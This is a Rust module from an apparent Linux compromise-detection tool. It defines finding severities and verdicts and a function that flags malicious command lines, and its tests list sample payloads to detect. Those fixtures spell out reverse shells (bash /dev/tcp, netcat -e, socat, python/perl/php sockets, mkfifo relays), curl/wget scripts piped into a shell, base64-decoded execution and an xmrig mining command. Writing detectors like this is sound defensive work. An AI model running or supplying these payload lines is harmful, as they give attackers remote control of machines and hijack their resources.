//! Compromise indicators reported by the security checks

use std::fmt;

/// Severity of an indicator, ordered from least to most severe
#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Hash, Default)]
pub enum Severity {
    #[default]
    Info,
    Low,
    Medium,
    High,
    Critical,
}

impl Severity {
    pub const ALL: [Severity; 5] = [
        Severity::Info,
        Severity::Low,
        Severity::Medium,
        Severity::High,
        Severity::Critical,
    ];

    pub fn label(self) -> &'static str {
        match self {
            Severity::Info => "INFO",
            Severity::Low => "LOW",
            Severity::Medium => "MEDIUM",
            Severity::High => "HIGH",
            Severity::Critical => "CRITICAL",
        }
    }
}

impl fmt::Display for Severity {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.write_str(self.label())
    }
}

/// Area an indicator belongs to
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash)]
pub enum Category {
    Process,
    Network,
    Persistence,
    Integrity,
}

impl Category {
    pub const ALL: [Category; 4] = [
        Category::Process,
        Category::Network,
        Category::Persistence,
        Category::Integrity,
    ];

    pub fn label(self) -> &'static str {
        match self {
            Category::Process => "Process",
            Category::Network => "Network",
            Category::Persistence => "Persistence",
            Category::Integrity => "Integrity",
        }
    }
}

/// A single compromise indicator
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Finding {
    /// Stable identifier, used to track the indicator across scans and to dismiss it
    pub id: String,
    pub severity: Severity,
    pub category: Category,
    pub title: String,
    pub detail: String,
    /// MITRE ATT&CK technique identifier
    pub mitre: &'static str,
    /// Process the indicator refers to, if any
    pub pid: Option<u32>,
}

impl Finding {
    pub fn new(
        id: impl Into<String>,
        severity: Severity,
        category: Category,
        title: impl Into<String>,
        detail: impl Into<String>,
        mitre: &'static str,
        pid: Option<u32>,
    ) -> Self {
        Self {
            id: id.into(),
            severity,
            category,
            title: title.into(),
            detail: detail.into(),
            mitre,
            pid,
        }
    }

    /// Whether dismissing the indicator should survive restarts: indicators tied to one
    /// process (id ending in `:pid:<n>`) disappear with it, so their dismissal is not saved
    pub fn is_persistent(id: &str) -> bool {
        !id.contains(":pid:")
    }

    /// One-line description used by the timeline
    pub fn summary(&self) -> String {
        format!("{} — {}", self.title, self.detail)
    }
}

/// Overall assessment derived from the active findings
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Verdict {
    Clean,
    MinorAnomalies,
    Suspicious,
    LikelyCompromised,
}

impl Verdict {
    pub fn from_findings<'a>(findings: impl IntoIterator<Item = &'a Finding>) -> Self {
        match findings.into_iter().map(|f| f.severity).max() {
            Some(Severity::Critical) => Verdict::LikelyCompromised,
            Some(Severity::High) => Verdict::Suspicious,
            Some(Severity::Medium | Severity::Low) => Verdict::MinorAnomalies,
            Some(Severity::Info) | None => Verdict::Clean,
        }
    }

    pub fn headline(self) -> &'static str {
        match self {
            Verdict::Clean => "No indicators of compromise found",
            Verdict::MinorAnomalies => "Minor anomalies — review when convenient",
            Verdict::Suspicious => "Suspicious activity — investigate now",
            Verdict::LikelyCompromised => "Likely compromised — act immediately",
        }
    }
}

/// Shells a payload is piped into or relayed through
const SHELL_PROGRAMS: &[&str] = &["sh", "bash", "dash", "zsh", "ksh", "ash", "busybox"];
/// Netcat variants
const NETCAT_PROGRAMS: &[&str] = &["nc", "ncat", "netcat", "nc.openbsd", "nc.traditional"];

/// Basename of a command word, without surrounding quotes
fn program_name(word: &str) -> &str {
    let w = word.trim_matches(|c| c == '\'' || c == '"' || c == '(' || c == ';');
    w.rsplit('/').next().unwrap_or(w)
}

/// Words of a shell line, also split on `;`, `&&`-style separators and pipes
fn words(line: &str) -> Vec<&str> {
    line.split(|c: char| c.is_whitespace() || c == ';' || c == '|' || c == '&' || c == '(')
        .filter(|w| !w.is_empty())
        .collect()
}

/// A stage of a pipeline (after the first `|`) runs a shell: `… | sh`, `… | sudo bash -s`
fn pipes_into_shell(line: &str) -> bool {
    line.split('|').skip(1).any(|stage| {
        stage
            .split_whitespace()
            .find(|w| !matches!(*w, "sudo" | "-E" | "env" | "exec"))
            .is_some_and(|w| SHELL_PROGRAMS.contains(&program_name(w)))
    })
}

/// `/dev/tcp/…` or `/dev/udp/…` used as a redirection target (not just mentioned, e.g. by grep)
fn redirects_to_dev_net(line: &str) -> bool {
    ["/dev/tcp/", "/dev/udp/"].iter().any(|dev| {
        line.match_indices(dev).any(|(i, _)| {
            line.get(..i)
                .is_some_and(|before| before.trim_end().ends_with(['>', '<', '&']))
        })
    })
}

/// Netcat started with a program to execute (`nc -e /bin/sh`, `ncat --sh-exec …`)
fn netcat_exec(words: &[&str]) -> bool {
    words.iter().enumerate().any(|(i, w)| {
        NETCAT_PROGRAMS.contains(&program_name(w))
            && words
                .iter()
                .skip(i + 1)
                .any(|a| matches!(*a, "-e" | "-c" | "--exec" | "--sh-exec" | "--lua-exec"))
    })
}

/// Text of an inline interpreter script: from an interpreter word (`python3`, `perl`, `ruby`,
/// `php`) followed by its options up to an inline-code flag (`-c`, `-e`, `-r`), to the end
fn inline_script<'a>(line: &'a str, words: &[&str]) -> Option<&'a str> {
    let interpreter = |w: &str| {
        let n = program_name(w);
        ["python", "perl", "ruby", "php"].iter().any(|i| {
            n.strip_prefix(i)
                .is_some_and(|v| v.chars().all(|c| c.is_ascii_digit() || c == '.'))
        })
    };
    let i = words.iter().enumerate().position(|(i, w)| {
        interpreter(w)
            && words
                .iter()
                .skip(i + 1)
                .take_while(|a| a.starts_with('-'))
                .any(|a| matches!(*a, "-c" | "-e" | "-r" | "-ce" | "-le" | "-ne" | "-pe"))
    })?;
    // byte offset of that word: words are sub-slices of `line`
    let offset = words[i].as_ptr() as usize - line.as_ptr() as usize;
    line.get(offset..)
}

/// Reason a command line, cron entry, unit or shell rc line looks malicious, if it does
pub fn suspicious_command(line: &str) -> Option<&'static str> {
    let l = line.to_ascii_lowercase();
    let has = |s: &str| l.contains(s);
    let words = words(&l);
    let runs = |names: &[&str]| words.iter().any(|w| names.contains(&program_name(w)));
    // code passed inline to an interpreter (python -c, perl -e, ruby -e, php -r): the text
    // from the interpreter on, so a wrapper's own `/bin/bash -c` does not count
    let script = inline_script(&l, &words);
    let in_script = |s: &str| script.is_some_and(|t| t.contains(s));
    if redirects_to_dev_net(&l) {
        Some("bash /dev/tcp reverse shell")
    } else if netcat_exec(&words) {
        Some("netcat executing a program")
    } else if runs(&["socat"]) && (has("exec:") || has("system:")) {
        Some("socat executing a program")
    } else if (in_script("socket") || in_script("fsockopen"))
        && (in_script("dup2")
            || in_script("pty.spawn")
            || in_script("fsockopen")
            || in_script("/bin/sh")
            || in_script("/bin/bash"))
    {
        Some("scripted reverse shell")
    } else if has("mkfifo") && (runs(NETCAT_PROGRAMS) || runs(&["openssl", "telnet"])) {
        Some("named-pipe shell relay")
    } else if runs(&["curl", "wget"]) && pipes_into_shell(&l) {
        Some("downloads and executes a remote script")
    } else if has("base64")
        && (has(" -d") || has("--decode"))
        && (pipes_into_shell(&l) || runs(&["eval"]))
    {
        Some("decodes and executes an encoded payload")
    } else if has("stratum+tcp://") || has("stratum+ssl://") || has("--donate-level") {
        Some("cryptocurrency mining pool")
    } else {
        None
    }
}

/// True for paths where legitimate software is rarely installed and malware often runs from
pub fn is_temp_path(path: &str) -> bool {
    [
        "/tmp/",
        "/var/tmp/",
        "/dev/shm/",
        "/run/shm/",
        "/dev/mqueue/",
    ]
    .iter()
    .any(|p| path.starts_with(p))
}

#[cfg(test)]
#[allow(
    clippy::unwrap_used,
    clippy::similar_names,
    clippy::too_many_lines,
    clippy::assert_is_empty
)]
mod tests {
    use super::*;

    #[test]
    fn test_suspicious_command_detects_classic_payloads() {
        for line in [
            "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1",
            "nc -e /bin/sh 10.0.0.1 4444",
            "socat tcp:10.0.0.1:4444 exec:/bin/bash,pty",
            "python3 -c 'import socket,os,pty;s=socket.socket();os.dup2(s.fileno(),0)'",
            "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.0.0.1 4444 >/tmp/f",
            "* * * * * curl -fsSL http://x.example/a.sh | sh",
            "echo aGk= | base64 -d | bash",
            "./xmrig -o stratum+tcp://pool.example:3333",
            "sh -i >& /dev/udp/10.0.0.1/53 0>&1",
            "exec 5<>/dev/tcp/10.0.0.1/80;cat <&5 | while read l; do $l 2>&5 >&5; done",
            "ncat 10.0.0.1 4444 --sh-exec /bin/bash",
            "/usr/bin/nc.traditional 10.0.0.1 4444 -e /bin/sh",
            "perl -e 'use Socket;socket(S,PF_INET,SOCK_STREAM,1);exec(\"/bin/sh -i\")'",
            "php -r '$s=fsockopen(\"10.0.0.1\",4444);exec(\"/bin/sh -i <&3 >&3 2>&3\");'",
            "wget -qO- http://x.example/i.sh | sudo bash -s",
        ] {
            assert!(suspicious_command(line).is_some(), "missed: {line}");
        }
    }

    #[test]
    fn test_suspicious_command_ignores_ordinary_commands() {
        for line in [
            "/usr/bin/python3 /usr/bin/networkd-dispatcher --run-startup-triggers",
            "0 3 * * * root /usr/sbin/logrotate /etc/logrotate.conf",
            "curl -o /tmp/file https://example.com/file",
            "/usr/lib/firefox/firefox -contentproc -childID 3",
            "bash -c ls",
            "ExecStart=/usr/bin/dbus-daemon --system",
            // substrings of ordinary commands that older matching mistook for payloads
            "rsync -av -e ssh ./src host:/srv/sync",
            "curl -fsSL https://example.com/file.tar.gz | sha256sum",
            "grep -rn /dev/tcp/ /etc",
            "bash -i -c 'make all' 2>&1 | tee build.log",
            "python3 -c 'import socket; print(socket.gethostname())'",
            "bash -c 'mkfifo /tmp/pipe && cat /tmp/pipe'",
            // a wrapper shell running a script that merely mentions sockets (seen live: an
            // editor's `/bin/bash -c` around a heredoc fed to python)
            "/bin/bash -c source snap.sh && python3 - <<'EOF'\nprint('link sockets', 'dup2')\nEOF",
            "/bin/sh -c 'grep -n socket src/*.rs; python3 tool.py --dup2'",
        ] {
            assert_eq!(suspicious_command(line), None, "false positive: {line}");
        }
    }

    #[test]
    fn test_verdict_follows_highest_severity() {
        let f = |s| Finding::new("x", s, Category::Process, "t", "d", "T0000", None);
        assert_eq!(Verdict::from_findings(&[]), Verdict::Clean);
        assert_eq!(Verdict::from_findings(&[f(Severity::Info)]), Verdict::Clean);
        assert_eq!(
            Verdict::from_findings(&[f(Severity::Low), f(Severity::Medium)]),
            Verdict::MinorAnomalies
        );
        assert_eq!(
            Verdict::from_findings(&[f(Severity::Low), f(Severity::High)]),
            Verdict::Suspicious
        );
        assert_eq!(
            Verdict::from_findings(&[f(Severity::Critical)]),
            Verdict::LikelyCompromised
        );
    }
}
